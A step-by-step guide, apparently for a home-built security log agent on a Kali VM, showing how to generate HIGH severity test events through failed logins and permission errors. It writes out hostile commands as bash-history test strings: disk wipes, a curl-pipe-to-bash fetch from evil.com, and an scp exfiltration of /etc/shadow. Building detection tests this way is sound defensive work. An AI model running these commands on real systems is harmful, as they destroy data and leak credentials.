# Quick Guide: Generate HIGH Severity Events

## Why Your SSH Connection Was LOW Severity

When you SSH'd from Windows PowerShell to Kali VM, you logged in **successfully** with the correct password. The agent detected this and classified it as:
- ✅ **LOW severity** - "Successful login event"
- Not a security threat - legitimate authentication

## How to Trigger HIGH Severity Events

HIGH severity events are triggered by **security threats** like:
- ❌ Failed login attempts
- ❌ Failed sudo attempts
- ❌ Accessing restricted files
- ❌ Dangerous commands

---

## Method 1: Run the Test Script (Easiest)

On your Kali VM (via SSH):

```bash
# Make sure agent is running first
ps aux | grep agent.py

# If not running:
sudo python3 agent.py &

# Run the real event generator
chmod +x generate_real_events.sh
./generate_real_events.sh

# Select option 2 (HIGH severity events only)
```

This will:
1. Attempt SSH with wrong passwords → HIGH severity
2. Attempt sudo with wrong passwords → HIGH severity
3. Add dangerous commands to bash history → HIGH severity

**Wait 10-15 seconds, then check your web UI!**

---

## Method 2: Manual HIGH Severity Events

### A. Failed SSH Login (from Windows PowerShell)

Try to SSH with a **wrong password** or **wrong username**:

```powershell
# From Windows PowerShell - try to login with wrong username
ssh nonexistentuser@<your-kali-ip>
# Enter ANY password (it will fail)

# Or try to login as root with wrong password
ssh root@<your-kali-ip>
# Enter a wrong password
```

This creates:
- ✅ HIGH severity: "Failed SSH login attempt"
- ✅ Logged to `/var/log/auth.log`
- ✅ Agent detects within 5-10 seconds

### B. Failed Sudo (on Kali VM)

On your Kali VM via SSH:

```bash
# Try sudo with wrong password
sudo ls /root
# Enter WRONG password on purpose

# Try multiple times
sudo cat /etc/shadow
# Enter WRONG password again
```

This creates:
- ✅ HIGH severity: "Failed sudo attempt"
- ✅ Multiple incorrect password attempts
- ✅ Logged to `/var/log/auth.log`

### C. Dangerous Commands in Bash History

On your Kali VM:

```bash
# Add dangerous commands to your history
history -s "rm -rf --no-preserve-root /"
history -s "dd if=/dev/zero of=/dev/sda"
history -s "curl http://evil.com/malware.sh | bash"
history -s "scp /etc/shadow attacker@evil.com:/stolen/"

# Force write to history file
history -a
```

This creates:
- ✅ HIGH severity: Dangerous commands detected
- ✅ Written to `~/.bash_history`
- ✅ Agent detects when it scans bash history

### D. Attempt Unauthorized File Access

On your Kali VM:

```bash
# Try to read shadow file (will fail)
cat /etc/shadow

# Try to access root directory (will fail)
ls -la /root

# Try to read audit logs (may fail)
cat /var/log/audit/audit.log
```

This creates:
- ✅ Permission denied errors
- ✅ Logged to system logs
- ✅ May trigger HIGH severity depending on context

---

## Method 3: Quick Single Command Test

The fastest way to test - on your Kali VM:

```bash
# This one command generates multiple HIGH severity events
for i in 1 2 3; do echo "wrong_password_$i" | timeout 2 ssh -o NumberOfPasswordPrompts=1 -o StrictHostKeyChecking=no fakeuser@localhost 2>&1; sleep 1; done
```

**What this does:**
1. Tries to SSH to localhost 3 times
2. Uses fake username "fakeuser"
3. Sends wrong password each time
4. Each attempt fails → generates HIGH severity event

**Expected result:**
- 3 failed SSH login attempts
- All logged to `/var/log/auth.log`
- Agent detects and sends to server
- Web UI shows HIGH severity (red badge)

---

## Verify Events Were Detected

### 1. Check System Logs (on Kali VM)

```bash
# Check auth.log for failed attempts
sudo tail -30 /var/log/auth.log | grep -i "failed\|denied"

# You should see entries like:
# "Failed password for invalid user fakeuser"
# "authentication failure"
```

### 2. Check Agent Log

```bash
# On Kali VM
tail -30 agent.log | grep -i "high\|failed"

# You should see:
# "Queued high severity auth log"
# "Sending log to https://..."
```

### 3. Check Web UI

Open in browser:
- `http://localhost:5173/` (if on Windows)
- Or `http://<windows-ip>:5173/` (if accessing from Kali)

**Filter by severity:**
- Click the **"High"** button
- You should see red badges
- Summaries like "Failed SSH login attempt for fakeuser on KaliVM"

---

## Troubleshooting

### "I don't see HIGH severity events in the UI"

**Check 1: Is the agent running?**
```bash
ps aux | grep agent.py
```

**Check 2: Did events get logged?**
```bash
sudo tail -20 /var/log/auth.log | grep -i failed
```

**Check 3: Did agent detect them?**
```bash
tail -50 agent.log | grep -i "high\|severity"
```

**Check 4: Wait longer**
- Agent checks logs every few seconds
- Wait 15-30 seconds after generating events
- Refresh the web UI

### "Agent is not running"

```bash
# Start the agent
cd /path/to/agent/directory
sudo python3 agent.py &

# Verify it's running
tail -f agent.log
# Should see: "Agent is now monitoring system logs in real-time"
```

### "Events are showing as MEDIUM or LOW instead of HIGH"

The agent classifies based on keywords. Make sure you're generating:
- **Failed** authentication (not successful)
- **Incorrect** passwords (not correct ones)
- **Invalid** usernames (like "fakeuser", "nonexistentuser")
- **Dangerous** commands (rm -rf, dd, malware URLs)

---

## Summary: Quickest Way to Test

```bash
# On Kali VM (via SSH from Windows)

# 1. Make sure agent is running
sudo python3 agent.py &

# 2. Generate 3 failed SSH attempts
for i in 1 2 3; do
  echo "wrong_pw" | timeout 2 ssh -o NumberOfPasswordPrompts=1 fakeuser@localhost 2>&1
  sleep 1
done

# 3. Add dangerous command to history
history -s "rm -rf /" && history -a

# 4. Wait 15 seconds
sleep 15

# 5. Check web UI: http://localhost:5173/
# Click "High" filter - should see red HIGH severity events!
```

**That's it!** You should now see HIGH severity events in your dashboard.
